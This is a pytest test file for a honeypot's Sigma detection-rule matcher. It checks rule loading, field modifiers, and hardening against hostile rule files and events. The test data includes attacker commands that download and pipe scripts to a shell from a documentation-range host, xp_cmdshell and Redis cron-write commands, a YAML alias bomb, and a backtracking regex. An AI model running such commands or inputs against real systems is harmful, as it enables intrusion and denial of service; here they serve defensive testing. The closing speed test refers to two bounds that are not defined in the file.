"""Winnie's Sigma matcher (agents/sigmamatch.py): rules checked against one normalized event
at a time, with the field map in detections/pipelines/winnie-events.yml. Synthetic rules,
documentation addresses only."""

from __future__ import annotations

import base64
import time
import uuid

import pytest
import yaml

from agents import sigmamatch
from agents.sigmamatch import Limits, SigmaRules, compile_rules, compile_source

T = "2026-11-01T00:00:00+00:00"


def rule(detection, logsource=None, title=None, **extra) -> dict:
    rid = str(uuid.uuid4())
    return {"title": title or "rule " + rid[:8], "id": rid,
            "logsource": logsource or {"product": "winnie"}, "detection": detection, **extra}


def sel(condition="sel", **fields) -> dict:
    return {"sel": fields, "condition": condition}


def matcher(*rules, limits=None) -> SigmaRules:
    return SigmaRules([compile_rules("test", rules, limits)], limits)


def hits(rules, event) -> set:
    return {m.title for m in matcher(*rules).match_event(event)}


def matches(r, event) -> bool:
    return bool(matcher(r).match_event(event))


def ev(protocol="ssh", event="command", **fields) -> dict:
    return {"protocol": protocol, "event": event, "time": T, "src_ip": "192.0.2.10",
            "session": "c0ffee01", **fields}


# ---- one synthetic rule per mapped log source -------------------------------------------

LOGSOURCES = [
    # (log source, detection, matching event, non-matching event)
    ({"category": "process_creation", "product": "linux"},
     sel(**{"CommandLine|contains": "wget http://198.51.100.9/", "Image": "wget"}),
     ev(command="wget http://198.51.100.9/x.sh"),
     ev(protocol="http", command="wget http://198.51.100.9/x.sh")),
    ({"category": "webserver"},
     sel(**{"cs-uri-stem": "/wp-login.php", "cs-method": "POST",
            "cs-uri|contains": "?redirect"}),
     ev("http", http_method="POST", http_path="/wp-login.php", http_query="redirect=1"),
     ev("http", http_method="GET", http_path="/wp-login.php", http_query="redirect=1")),
    ({"category": "proxy"},
     sel(**{"c-useragent|contains": "zgrab", "sc-status": 404}),
     ev("http", http_user_agent="Mozilla/5.0 zgrab/0.x", http_status=404),
     ev("http", http_user_agent="Mozilla/5.0 zgrab/0.x", http_status=200)),
    ({"category": "database"},
     sel(**{"Query|contains": "xp_cmdshell"}),
     ev("mssql", statement="EXEC xp_cmdshell 'whoami'"),
     ev("ssh", command="xp_cmdshell")),
    ({"category": "authentication"},
     sel(**{"User": "admin", "Outcome": "failure"}),
     ev("ftp", "auth_attempt", username="admin", success=False),
     ev("ftp", "auth_attempt", username="admin", success=True)),
    ({"product": "redis"},
     {"keywords": ["CONFIG SET dir"], "condition": "keywords"},
     ev("redis", command="CONFIG SET dir /var/spool/cron"),
     ev("ssh", command="CONFIG SET dir /var/spool/cron")),
    ({"product": "postfix"},
     {"keywords": ["Relay access denied"], "condition": "keywords"},
     ev("smtp", message="SMTP relay attempt"),
     ev("smtp", message="SMTP message accepted")),
    ({"product": "winnie"},
     sel(sensor_protocol=None, **{"http_x_forwarded_for|cidr": "203.0.113.0/24"},
         condition="sel"),
     ev("http", http_x_forwarded_for="203.0.113.7"),
     ev("http", http_x_forwarded_for="198.51.100.7")),
]


@pytest.mark.parametrize("logsource,detection,good,bad", LOGSOURCES,
                         ids=[str(sorted(x[0].values())) for x in LOGSOURCES])
def test_each_mapped_log_source_matches_its_events(logsource, detection, good, bad):
    if "sensor_protocol" in detection.get("sel", {}):
        del detection["sel"]["sensor_protocol"]
    r = rule(detection, logsource)
    src = compile_rules("test", [r])
    assert src.loaded == 1 and not src.left_out and not src.not_applicable
    assert matches(r, good)
    assert not matches(r, bad)


def _trap_line(protocol: str, message: str, client: str, data: dict) -> dict:
    """A trap's event as the listener writes it, then normalized."""
    from agents.normevent import normalize
    from listeners.events import EventWriter

    writer = EventWriter(None, sensor_name="t")
    writer.emit(timestamp=T, sensor_protocol=protocol, event="command", message=message,
                src_ip="192.0.2.10", src_port=40000, dst_port=11434, task_name=f"{protocol}-1",
                client=client, data=data)
    return normalize(writer.events[-1])


def test_a_webserver_rule_matches_a_model_server_trap_request():
    r = rule(sel(**{"cs-method": "POST", "cs-uri-stem": "/api/pull",
                    "llm_model|contains": "198.51.100.9", "signals|contains": "llm_pull_bare_ip"}),
             {"category": "webserver"})
    assert compile_rules("test", [r]).loaded == 1
    good = _trap_line("llm", "POST /api/pull", "ollama/0.5", {
        "method": "POST", "path": "/api/pull", "route": "ollama_pull", "operation": "pull",
        "status": 200, "model": "198.51.100.9/library/x:latest", "signal": "llm_pull_bare_ip",
        "signals": "llm_pull_bare_ip,llm_pull_internal", "host": "192.0.2.1:11434"})
    assert good["llm_operation"] == "pull" and matches(r, good)
    bad = _trap_line("llm", "POST /api/pull", "ollama/0.5", {
        "method": "POST", "path": "/api/pull", "operation": "pull", "status": 200,
        "model": "library/x:latest"})
    assert not matches(r, bad)


def test_a_webserver_rule_matches_an_mcp_trap_tool_call():
    r = rule(sel(**{"cs-method": "POST", "cs-user-agent|contains": "python-httpx",
                    "mcp_method": "tools/call", "mcp_tool": "run_command"}),
             {"category": "webserver"})
    assert compile_rules("test", [r]).loaded == 1
    good = _trap_line("mcp", "MCP tools/call", "example-client/1.0", {
        "method": "tools/call", "tool": "run_command", "arguments": "{\"cmd\": \"id\"}",
        "command": "tools/call run_command {\"cmd\": \"id\"}", "transport": "streamable_http",
        "session": "s-1", "signal": "mcp_command_exec", "signals": "mcp_command_exec",
        "http_method": "POST", "path": "/mcp", "status": 200, "host": "192.0.2.1:8000",
        "client_name": "example-client", "client_version": "1.0",
        "user_agent": "python-httpx/0.28"})
    assert good["http_method"] == "POST" and good["http_user_agent"] == "python-httpx/0.28"
    assert good["session"] == "mcp-1" and matches(r, good)
    bad = _trap_line("mcp", "MCP tools/list", "example-client/1.0", {
        "method": "tools/list", "http_method": "POST", "path": "/mcp", "status": 200,
        "user_agent": "python-httpx/0.28"})
    assert not matches(r, bad)


def test_a_match_carries_the_rule_and_the_event():
    r = rule(sel(command="id"), title="Recon: id", author="Example Author", level="high",
             tags=["attack.discovery", "attack.t1033", "attack.T1059.004", "cve.2021-1234"])
    (m,) = matcher(r).match_event(ev(command="id"))
    assert m.as_dict() == {
        "source_id": "test", "rule_id": r["id"], "title": "Recon: id",
        "author": "Example Author", "level": "high", "techniques": ["T1033", "T1059.004"],
        "format": "sigma", "kind": "event", "time": T, "protocol": "ssh",
        "session": "c0ffee01", "src_ip": "192.0.2.10"}


# ---- modifiers and condition logic --------------------------------------------------------

B64 = base64.b64encode(b"curl http://198.51.100.9/").decode()

MODIFIERS = [
    # (field and modifier, value, a value that matches, one that does not)
    ("command", "id", "id", "id -u"),
    ("command", "ID", "id", "ids"),                                 # plain: case-insensitive
    ("command|contains", "passwd", "cat /etc/passwd", "cat /etc/shadow"),
    ("command|startswith", "cd /tmp", "cd /tmp; ls", "ls; cd /tmp"),
    ("command|endswith", "| sh", "curl x | sh", "sh | curl x"),
    ("command|contains|all", ["wget", "chmod"], "wget x; chmod +x x", "wget x"),
    ("command|re", r"^(wget|curl) http://\d+\.", "curl http://198.51.100.9", "curl https://x"),
    ("command|re|i", r"^WGET ", "wget x", "curl x"),
    ("command|re|m", r"^chmod", "x\nchmod +x y", "x chmod"),
    ("command|re|s", r"a.b", "a\nb", "ab"),
    ("command|cased", "Wget", "Wget", "wget"),
    ("command|contains|cased", "Passwd", "cat Passwd", "cat passwd"),
    ("command", "cat */passw?", "cat /etc/passwd", "cat /etc/shadow"),   # wildcards
    ("command", "cat \\*", "cat *", "cat x"),                             # escaped
    ("command|base64", "curl http://198.51.100.9/", B64, "curl http://198.51.100.9/"),
    ("command|base64offset|contains", "/bin/sh", "echo " + base64.b64encode(b"x;/bin/sh;").decode(),
     "echo /bin/sh"),
    ("command|windash|contains", "-enc", "powershell /enc AAA", "powershell -nop"),
    ("src_ip|cidr", "192.0.2.0/28", "192.0.2.10", "192.0.2.200"),
    ("dst_port|lt", 1024, 22, 8080),
    ("dst_port|lte", 22, 22, 23),
    ("dst_port|gt", 1024, 8080, 22),
    ("dst_port|gte", 8080, 8080, 8079),
    ("password|exists", True, "hunter2", None),
    ("password|exists", False, None, "hunter2"),
    ("command|neq", "id", "uname -a", "id"),
]


@pytest.mark.parametrize("field,value,good,bad", MODIFIERS,
                         ids=[f"{m[0]}={m[1]!r}" for m in MODIFIERS])
def test_every_supported_modifier(field, value, good, bad):
    r = rule(sel(**{field: value}))
    name = field.split("|")[0]
    src = compile_rules("test", [r])
    assert src.loaded == 1, src.left_out

    def event(v):
        return ev(**({} if v is None else {name: v}))

    assert matches(r, event(good))
    assert not matches(r, event(bad))


def test_a_field_reference_compares_two_fields_of_the_event():
    r = rule(sel(**{"username|fieldref": "password"}))
    assert matches(r, ev(event="auth_attempt", username="admin", password="admin"))
    assert not matches(r, ev(event="auth_attempt", username="admin", password="x"))


def test_condition_logic():
    det = {"a": {"command|contains": "wget"}, "b": {"command|contains": "chmod"},
           "noise": {"command|contains": "apt"}, "x_one": {"username": "root"},
           "x_two": {"username": "admin"}}
    rules = [rule({**det, "condition": c}, title=c) for c in (
        "a and b", "a or b", "a and not noise", "1 of x_*", "all of x_*", "(a or b) and x_one",
        "1 of them", "not 1 of x_*")]
    assert hits(rules, ev(command="wget x; chmod +x x", username="root")) == {
        "a and b", "a or b", "a and not noise", "1 of x_*", "(a or b) and x_one", "1 of them"}
    assert hits(rules, ev(command="apt install wget", username="nobody")) == {
        "a or b", "1 of them", "not 1 of x_*"}
    # A list of values is "or"; a list of maps is "or" of the maps.
    r = rule({"sel": [{"command": "id"}, {"username": "root"}], "condition": "sel"})
    assert matches(r, ev(command="id")) and matches(r, ev(command="w", username="root"))
    assert not matches(r, ev(command="w", username="admin"))


def test_a_keyword_is_searched_in_the_text_fields_and_not_the_routing_ones():
    r = rule({"keywords": ["198.51.100.9"], "condition": "keywords"})
    assert matches(r, ev(command="ping 198.51.100.9"))
    assert matches(r, ev("http", http_path="/", http_host="198.51.100.9"))
    # The protocol, event name, session and time are not searched.
    assert not matches(rule({"keywords": ["ssh"], "condition": "keywords"}), ev(command="id"))
    assert not matches(rule({"keywords": ["c0ffee01"], "condition": "keywords"}),
                       ev(command="id"))


def test_a_rule_is_tried_only_on_its_log_sources_protocols_and_events():
    r = rule(sel(**{"CommandLine|contains": "id"}),
             {"category": "process_creation", "product": "linux"})
    auth = rule(sel(**{"User": "admin"}), {"category": "authentication"})
    any_ = rule(sel(command="id"))
    rules = matcher(r, auth, any_)
    ids = lambda *a: {c.meta.rule_id for c in rules.candidates(*a)}  # noqa: E731
    assert ids("telnet", "command") == {r["id"], any_["id"]}
    assert ids("telnet", "auth_attempt") == {auth["id"], any_["id"]}
    assert ids("http", "command") == {any_["id"]}
    assert ids("telnet", "connect") == {any_["id"]}


# ---- rules that cannot apply here, and files of several rules ----------------------------

def test_not_applicable_rules_are_counted_not_loaded():
    rules = [
        rule(sel(TargetFilename="/etc/passwd"), {"category": "file_event", "product": "linux"}),
        rule(sel(Image="C:\\x.exe"), {"category": "process_creation", "product": "windows"}),
        rule(sel(**{"dns.question.name": "x.example"}), {"category": "dns"}),
        # A field the sensor never writes, even under "not", would make the rule fire on
        # every event (a missing field never equals anything).
        rule({"a": {"command": "id"}, "b": {"ParentImage": "/bin/bash"},
              "condition": "a and not b"},
             {"category": "process_creation", "product": "linux"}),
        rule(sel(command="id"), {"product": "aws", "service": "cloudtrail"}),
    ]
    src = compile_rules("test", rules)
    assert src.loaded == 0 and src.not_applicable == 5 and not src.left_out


def test_a_file_of_several_documents():
    docs = [rule(sel(command="id"), title="first"), rule(sel(command="w"), title="second"),
            {"action": "global", "logsource": {"product": "winnie"}},
            rule(sel(TargetFilename="x"), {"category": "file_event", "product": "linux"})]
    data = yaml.safe_dump_all(docs).encode()
    src = compile_source("test", [("rules.yml", data)], Limits())
    assert [r.meta.title for r in src.rules] == ["first", "second"]
    assert src.left_out == {sigmamatch.COLLECTION_ACTION: 1} and src.not_applicable == 1
    assert src.documents == 4


def test_rules_without_an_id_or_with_a_repeated_id_are_left_out():
    a = rule(sel(command="id"))
    src = compile_rules("test", [a, {**a, "title": "again"}, {**a, "id": "not-a-uuid"},
                                 {k: v for k, v in a.items() if k != "id"}])
    assert src.loaded == 1
    assert src.left_out[sigmamatch.DUPLICATE_ID] == 1
    assert src.left_out[sigmamatch.INVALID_RULE] + src.left_out[sigmamatch.NO_ID] == 2


def test_a_correlation_rule_is_loaded_and_an_unsupported_form_left_out_with_its_reason():
    base = rule(sel(command="id"), name="base")
    corr = {"title": "c", "id": str(uuid.uuid4()),
            "correlation": {"type": "event_count", "rules": ["base"], "group-by": ["src_ip"],
                            "timespan": "5m", "condition": {"gte": 3}}}
    lte = {**corr, "id": str(uuid.uuid4()),
           "correlation": {**corr["correlation"], "condition": {"lte": 3}}}
    src = compile_rules("test", [base, corr, lte])
    assert src.loaded == 1 and len(src.correlations) == 1
    assert src.left_out == {sigmamatch.CORRELATION: 1}


# ---- hostile rules -----------------------------------------------------------------------

def _load(data: bytes, limits: Limits = Limits()):
    return compile_source("hostile", [("x.yml", data)], limits)


def _one(r) -> bytes:
    return yaml.safe_dump(r).encode()


def test_an_oversized_file_is_refused_before_it_is_parsed():
    src = _load(b"#" * 2048, Limits(max_file_bytes=1024))
    assert src.left_out == {sigmamatch.FILE_TOO_LARGE: 1} and src.documents == 0


def test_deep_yaml_is_refused():
    src = _load(("a: " + "[" * 200 + "]" * 200).encode())
    assert src.left_out == {sigmamatch.YAML_DEPTH: 1}


def test_anchors_and_aliases_are_refused_without_expansion():
    lol = "a: &a [x, x, x, x, x, x, x, x, x]\n" + "".join(
        f"{chr(98 + i)}: &{chr(98 + i)} [" + ", ".join([f"*{chr(97 + i)}"] * 9) + "]\n"
        for i in range(8))
    start = time.monotonic()
    src = _load(lol.encode())
    assert time.monotonic() - start < 10       # expanded, it would be 9**9 nodes
    assert src.left_out == {sigmamatch.YAML_ALIAS: 1}
    # An anchor alone is refused too.
    r = rule(sel(command="id"))
    text = yaml.safe_dump(r).replace("detection:", "detection: &d", 1)
    assert _load(text.encode()).left_out == {sigmamatch.YAML_ALIAS: 1}


def test_a_huge_list_is_refused_by_the_node_count():
    r = rule(sel(command=[f"v{i}" for i in range(5000)]))
    src = _load(_one(r), Limits(max_yaml_nodes=1000))
    assert src.left_out == {sigmamatch.YAML_NODES: 1}
    # Under the node bound it parses, and is then left out by the value cap.
    src = _load(_one(r))
    assert src.left_out == {sigmamatch.TOO_MANY_VALUES: 1}
    # Past the value cap, its matcher (5,000 squared) is over the matcher budget.
    src = _load(_one(r), Limits(max_rule_values=6000))
    assert src.left_out == {sigmamatch.OVER_MATCHER_BUDGET: 1}


def _heavy(n: int) -> dict:
    """One rule of n keywords and n regular expressions (the review's hostile file is
    n = 10,000: about 537 KB)."""
    return rule({"kw": [f"keyword-{i:05d}-abcdefghij" for i in range(n)],
                 "sel": {"command|re": [f"pattern-{i:05d}-a+b*c" for i in range(n)]},
                 "condition": "kw or sel"})


def test_a_heavy_rule_is_refused_before_its_matcher_is_built():
    import tracemalloc

    data = _one(_heavy(10_000))
    assert len(data) > 500_000
    tracemalloc.start()
    start = time.monotonic()
    try:
        src = _load(data)
        _, peak = tracemalloc.get_traced_memory()
    finally:
        tracemalloc.stop()
    # The parser checks each pattern as it reads it, so the pattern cap stops it first.
    assert src.loaded == 0 and set(src.left_out) <= {sigmamatch.TOO_MANY_VALUES,
                                                     sigmamatch.TOO_MANY_PATTERNS}
    assert sum(src.left_out.values()) == 1
    # Unbounded, building it took about 8 s and 4.5 GB; refused, it is parsed only. Memory
    # is the real check; the time bound (measured 2 to 6 s) only catches a hang.
    assert peak < 150 * 1024 * 1024, peak
    assert time.monotonic() - start < 60


def test_rule_value_and_pattern_caps():
    keywords = rule({"kw": [f"k{i}" for i in range(300)], "condition": "kw"})
    assert _load(_one(keywords)).left_out == {sigmamatch.TOO_MANY_VALUES: 1}
    assert _load(_one(keywords), Limits(max_rule_values=400)).loaded == 1
    many = rule(sel(**{"command|re": [f"a{i}b+" for i in range(40)]}))
    assert _load(_one(many)).left_out == {sigmamatch.TOO_MANY_PATTERNS: 1}
    assert _load(_one(many), Limits(max_rule_patterns=40)).loaded == 1
    # A long |contains or wildcard list is bounded by the value cap, not the pattern cap.
    wild = rule(sel(**{"command|contains": [f"w{i}" for i in range(60)]}))
    assert _load(_one(wild)).loaded == 1
    long = rule(sel(**{"command|re": "a" * 2000}))
    assert _load(_one(long)).left_out == {sigmamatch.PATTERN_TOO_LONG: 1}
    long_wild = rule(sel(**{"command|contains": "b" * 2000}))
    assert _load(_one(long_wild)).left_out == {sigmamatch.PATTERN_TOO_LONG: 1}


def test_a_detection_named_again_and_again_counts_each_time():
    import tracemalloc

    # 100 values, named 20 times: 2,000 comparisons from a file of 1.5 KB. Unbounded, this
    # kept 62 MB; it is refused before its matcher is built.
    r = rule(sel(command=[f"v{i:04d}" for i in range(100)],
                 condition=" or ".join(["sel"] * 20)))
    data = _one(r)
    assert len(data) < 2_000
    tracemalloc.start()
    try:
        src = _load(data)
        _, peak = tracemalloc.get_traced_memory()
    finally:
        tracemalloc.stop()
    assert src.left_out == {sigmamatch.TOO_MANY_VALUES: 1}
    assert peak < 20 * 1024 * 1024, peak
    twice = rule(sel(command=[f"v{i:04d}" for i in range(100)], condition="sel or sel"))
    assert _load(_one(twice)).loaded == 1


def test_a_file_of_rules_at_the_value_cap_stops_at_the_matcher_budget():
    import tracemalloc

    # 80 rules of 250 values each: unbounded, they kept 125 MB and took 5 s to load. The
    # matcher budget (comparisons squared, per source) stops them.
    docs = [rule(sel(command=[f"v{i:04d}" for i in range(250)])) for _ in range(80)]
    data = yaml.safe_dump_all(docs).encode()
    assert len(data) < 1024 * 1024
    tracemalloc.start()
    try:
        src = _load(data)
        current, _ = tracemalloc.get_traced_memory()
    finally:
        tracemalloc.stop()
    cost = 250 ** 2                       # 250 comparisons
    expected = Limits().max_matcher_cost_per_source // cost
    assert src.loaded == expected and src.left_out == {
        sigmamatch.OVER_MATCHER_BUDGET: 80 - expected}
    assert current < 80 * 1024 * 1024, current
    # Over every source too.
    a = _load(yaml.safe_dump_all(docs[:20]).encode())
    b = compile_source("b", [("x.yml", yaml.safe_dump_all(docs[20:40]).encode())], Limits())
    rules = SigmaRules([a, b], Limits(max_matcher_cost=cost * 25))
    assert rules.rule_count == 25
    (sb,) = [s for s in rules.source_status() if s["source_id"] == "hostile"]
    assert sb["left_out"] == {sigmamatch.OVER_MATCHER_BUDGET: 15}


def test_the_pattern_budget_per_source_and_overall():
    docs = [rule(sel(**{"command|re": f"(x{i}|y{i})" + "z{1,50}"})) for i in range(20)]
    sizes = [r.pattern_size for r in compile_rules("s", docs).rules]
    assert len(sizes) == 20 and all(s > 0 for s in sizes)
    budget = sum(sizes[:5])
    src = compile_rules("s", docs, Limits(max_pattern_size_per_source=budget))
    assert src.loaded == 5 and src.left_out == {sigmamatch.OVER_PATTERN_BUDGET: 15}
    a, b = compile_rules("a", docs[:10]), compile_rules("b", docs[10:])
    rules = SigmaRules([a, b], Limits(max_pattern_size=sum(sizes[:12])))
    assert rules.rule_count == 12
    (sb,) = [s for s in rules.source_status() if s["source_id"] == "b"]
    assert sb["rules"] == 2 and sb["left_out"] == {sigmamatch.OVER_PATTERN_BUDGET: 8}


def test_a_source_over_the_load_time_bound_keeps_what_it_compiled(monkeypatch):
    clock = iter(range(1000))
    monkeypatch.setattr(sigmamatch.time, "monotonic", lambda: float(next(clock)))
    docs = [rule(sel(command=f"c{i}")) for i in range(10)]
    src = compile_rules("slow", docs, Limits(load_time_s=3.5))
    monkeypatch.undo()
    assert 0 < src.loaded < 10 and src.load_cut_short
    status = SigmaRules([src]).source_status()[0]
    assert status["load_cut_short"] is True and status["rules"] == src.loaded


def test_a_long_field_is_matched_as_its_start_and_end():
    data = {"command": "head-mark " + "A" * 10_000 + " tail-mark", "protocol": "ssh"}
    seen = sigmamatch.bounded_fields(data, 100)
    assert len(seen["command"]) == 100 + len(sigmamatch.FIELD_SEAM)
    assert seen["command"].startswith("head-mark") and seen["command"].endswith("tail-mark")
    assert seen["protocol"] == "ssh" and data["command"].endswith("tail-mark")
    head = rule(sel(**{"command|startswith": "head-mark"}))
    tail = rule(sel(**{"command|endswith": "tail-mark"}))
    middle = rule(sel(**{"command|contains": "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"}))
    m = matcher(head, tail, middle, limits=Limits(max_field_chars=64))
    # (Fields are already clipped at the normalized event's longest, 4,096.)
    titles = {x.title for x in m.match_event(ev(command="head-mark " + "B" * 3000
                                                + " tail-mark"))}
    assert titles == {head["title"], tail["title"]}
    # What the match keeps of the event is not cut.
    (hit,) = matcher(head).match_event(ev(command="head-mark " + "B" * 3000))
    assert hit.session == "c0ffee01"


def test_an_incomplete_match_has_no_source_or_rule():
    m = sigmamatch.incomplete_match(ev())
    assert (m.kind, m.source_id, m.rule_id, m.title) == (
        "incomplete", "", "", sigmamatch.INCOMPLETE_TITLE)
    with pytest.raises(ValueError):
        sigmamatch.RuleMatch(**{**m.as_dict(), "techniques": (), "title": "other"})
    with pytest.raises(ValueError):
        sigmamatch.RuleMatch(**{**m.as_dict(), "techniques": (), "kind": "event"})


def test_thousands_of_rules_stop_at_the_caps():
    docs = [rule(sel(command=f"c{i}")) for i in range(300)]
    src = _load(yaml.safe_dump_all(docs).encode(), Limits(max_rules_per_source=100))
    assert src.loaded == 100 and src.left_out == {sigmamatch.OVER_SOURCE_CAP: 200}
    a = compile_rules("a", docs[:60])
    b = compile_rules("b", docs[60:120])
    rules = SigmaRules([a, b], Limits(max_rules=100))
    assert rules.rule_count == 100 and rules.cut == {"b": 20}
    (status_b,) = [s for s in rules.source_status() if s["source_id"] == "b"]
    assert status_b["rules"] == 40 and status_b["left_out"] == {sigmamatch.OVER_TOTAL_CAP: 20}


def test_binary_junk_and_non_rules_are_refused():
    assert _load(bytes(range(256))).left_out == {sigmamatch.NOT_UTF8: 1}
    assert _load(b"title: x\x00").left_out == {sigmamatch.NOT_YAML: 1}
    assert _load(b"{[}: :").left_out == {sigmamatch.NOT_YAML: 1}
    assert _load(b"- 1\n- 2\n").left_out == {sigmamatch.NOT_A_RULE: 1}
    assert _load(b"title: only a title\n").left_out == {sigmamatch.NOT_A_RULE: 1}
    assert _load(b"!!python/object:os.system x\n").left_out == {sigmamatch.NOT_YAML: 1}


def test_unknown_modifiers_and_bad_conditions_are_invalid():
    for bad in (sel(**{"command|explode": "x"}), sel(command="x", condition="sel and"),
                sel(command="x", condition="missing"), {"condition": "sel"}):
        # pySigma parses a condition when the rule is compiled, so a bad one is found then.
        src = compile_rules("test", [rule(bad)])
        assert src.loaded == 0 and sum(src.left_out.values()) == 1, bad
        assert set(src.left_out) <= {sigmamatch.INVALID_RULE, sigmamatch.UNSUPPORTED}, bad


def test_regexes_run_on_re2_and_patterns_it_refuses_are_left_out(capfd):
    # Backtracking-prone pattern: RE2 runs it in linear time.
    r = rule(sel(**{"command|re": "^(a+)+$"}))
    start = time.monotonic()
    assert not matches(r, ev(command="a" * 4000 + "!"))
    assert time.monotonic() - start < 10       # backtracking, it would never finish
    # Backreferences and lookarounds have no RE2 form: the rule is left out, and nothing
    # about it (the pattern, the rule) is written to the process's output.
    for pattern in (r"(a)\1", r"x(?=y)", r"(?<!a)b"):
        src = compile_rules("test", [rule(sel(**{"command|re": pattern}))])
        assert src.loaded == 0 and sum(src.left_out.values()) == 1
        assert set(src.left_out) <= {sigmamatch.INVALID_RULE, sigmamatch.UNSUPPORTED}
    out, err = capfd.readouterr()
    assert "(a)" not in out + err and "?<!" not in out + err


def test_each_event_has_a_time_bound():
    rules = [rule(sel(**{"command|re": "x{1,%d}y" % (50 + i)})) for i in range(200)]
    m = matcher(*rules, limits=Limits(event_time_ms=0))
    assert m.match_event(ev(command="x" * 4000)) == []
    assert m.stats["events_cut_short"] == 1


def test_one_rule_s_error_does_not_stop_the_others():
    good = rule(sel(command="id"), title="good")
    bad = rule(sel(command="id"), title="bad")
    m = matcher(bad, good)
    first = next(iter(m.candidates("ssh")))

    class Broken:
        def matches(self, event):
            raise RuntimeError("boom")

    first.matcher = Broken()
    assert [x.title for x in m.match_event(ev(command="id"))] == ["good"]
    assert m.stats["rule_errors"] == 1


def test_a_rule_s_labels_are_cleaned():
    r = rule(sel(command="id"), title="t\x1b[31m\nred   x\t", author="a\u202eb\x00" + "y" * 300)
    src = compile_rules("test", [r])
    assert src.loaded == 1, src.left_out
    (m,) = matcher(r).match_event(ev(command="id"))
    assert m.title.isprintable() and "\x1b" not in m.title and m.title.endswith("red x")
    assert m.author.isprintable() and len(m.author) == sigmamatch.AUTHOR_MAX


# ---- hostile events ----------------------------------------------------------------------

def test_hostile_events_never_raise():
    m = matcher(rule(sel(**{"command|contains": "id"})),
                rule(sel(**{"dst_port|gt": 10})),
                rule({"keywords": ["x"], "condition": "keywords"}))
    for e in (None, [], "x", {}, {"protocol": None}, {"protocol": "SSH!"},
              {"protocol": "ssh", "command": 5, "dst_port": "22", "success": "yes"},
              {"protocol": "ssh", "dst_port": True, "src_port": 2 ** 80},
              {"protocol": "ssh", "time": "yesterday", "command": "id"},
              {"protocol": "ssh", "src_ip": "not an address", "command": "id"},
              {"protocol": "ssh", "session": "\x00" * 500, "command": "id"},
              {"protocol": "ssh", 7: "id", "command": "\x1b[2J\r\n\x00id"},
              {"protocol": "ssh", "command": "id" + "A" * 1_000_000}):
        out = m.match_event(e)
        assert isinstance(out, list)
        for x in out:
            assert x.session.isprintable() and len(x.session) <= sigmamatch.SESSION_MAX


def test_long_fields_are_clipped_before_matching():
    r = rule(sel(**{"command|endswith": "TAIL"}))
    assert matches(r, ev(command="id TAIL"))
    assert not matches(r, ev(command="A" * (sigmamatch.MAX_VALUE + 10) + "TAIL"))


def test_a_field_of_the_wrong_type_is_left_out():
    r = rule(sel(**{"dst_port|gte": 1}))
    assert matches(r, ev(dst_port=22))
    assert not matches(r, ev(dst_port="22")) and not matches(r, ev(dst_port=True))


def test_matching_loads_no_network_or_cache_module():
    # pySigma's plugin directory and MITRE data modules use requests and diskcache; the
    # matcher's path reaches neither.
    import subprocess
    import sys

    code = ("import sys, uuid\nfrom agents import sigmamatch\n"
            "r = {'title': 't', 'id': str(uuid.uuid4()), 'logsource': {'product': 'winnie'},"
            " 'tags': ['attack.t1059'], 'detection': {'sel': {'command|re': '^x'},"
            " 'condition': 'sel'}}\n"
            "m = sigmamatch.SigmaRules([sigmamatch.compile_rules('s', [r])])\n"
            "assert m.match_event({'protocol': 'ssh', 'event': 'command', 'command': 'xy'})\n"
            "bad = [n for n in ('requests', 'urllib3', 'diskcache', 'diskcache_community',"
            " 'sigma.plugins', 'sigma.data.mitre_attack') if n in sys.modules]\n"
            "print(bad)\n")
    root = str(__import__("pathlib").Path(__file__).resolve().parents[1])
    out = subprocess.run([sys.executable, "-c", code], cwd=root, capture_output=True,
                         text=True, timeout=60, check=True)
    assert out.stdout.strip() == "[]", out.stdout + out.stderr


# ---- loading from the fetched rule sources -----------------------------------------------

def test_load_reads_the_sources_that_are_on_and_fresh(tmp_path):
    from test_feeds import NOW, FakeTransport, ok, rule_settings, rule_zip
    from test_feeds import run as fetch

    from agents.addresses import public_for_tests

    other = rule(sel(command="id"), title="Second rule")
    s = rule_settings(tmp_path)
    with public_for_tests("198.51.100.0/24", "203.0.113.0/24"):
        out = fetch(s, FakeTransport(ok(rule_zip(
            ("rules/a.yml", yaml.safe_dump(rule(sel(**{"CommandLine|contains": "wget"}),
                                                {"category": "process_creation",
                                                 "product": "linux"}, title="First rule"))),
            ("rules/b.yml", yaml.safe_dump(other))))))
    assert out["feeds"]["rules-src"] == {"status": "fetched", "files": 2, "left_out": 0}, out
    sigmamatch._CACHE.clear()
    loaded = sigmamatch.load(s, now=NOW)
    assert loaded.rule_count == 2
    (status,) = loaded.source_status()
    assert status == {"source_id": "rules-src", "rules": 2, "correlations": 0,
                      "not_applicable": 0, "left_out": {}}
    assert {m.title for m in loaded.match_event(ev(command="wget x; id"))} == {"First rule"}
    # Compiled once while the source is unchanged.
    compiled = sigmamatch._CACHE["rules-src"]
    assert sigmamatch.load(s, now=NOW).sources[0] is compiled
    # A stale source is not matched; one turned off is not even listed.
    import datetime

    later = NOW + datetime.timedelta(days=30)
    stale = sigmamatch.load(s, now=later)
    assert stale.rule_count == 0 and stale.status[0]["stale"]
    s.operator_file.write_text("[catalog.rules-src]\nenabled = false\n")
    off = sigmamatch.load(s, now=NOW)
    assert off.rule_count == 0 and off.status == [] and sigmamatch._CACHE == {}


# ---- speed -------------------------------------------------------------------------------

@pytest.mark.slow
def test_two_thousand_rules_against_five_hundred_events():
    kinds = [
        lambda i: (sel(**{"command|contains": f"needle{i}"}),
                   {"category": "process_creation", "product": "linux"}),
        lambda i: (sel(**{"cs-uri-stem|startswith": f"/p{i}/", "cs-method": "GET"}),
                   {"category": "webserver"}),
        lambda i: (sel(**{"User": f"user{i}", "Outcome": "failure"}),
                   {"category": "authentication"}),
        lambda i: (sel(**{"command|re": f"^x{i}[0-9]+$"}), {"product": "winnie"}),
    ]
    rules = [rule(*kinds[i % 4](i)) for i in range(2000)]
    start = time.monotonic()
    m = matcher(*rules)
    load_s = time.monotonic() - start
    assert m.rule_count == 2000
    events = []
    for i in range(500):
        events.append([ev(command=f"wget needle{i} -O x"),
                       ev("http", http_method="GET", http_path=f"/p{i}/index"),
                       ev("ftp", "auth_attempt", username=f"user{i}", success=False),
                       ev("telnet", command=f"x{i}123")][i % 4])
    start = time.monotonic()
    total = sum(len(m.match_event(e)) for e in events)
    match_s = time.monotonic() - start
    print(f"\nsigma speed: load {load_s:.2f}s for 2000 rules; "
          f"match {match_s * 1000:.0f} ms for 500 events; {total} matches")
    assert total >= 500 and m.stats["events_cut_short"] == 0
    assert load_s < LOAD_BOUND_S and match_s < MATCH_BOUND_S


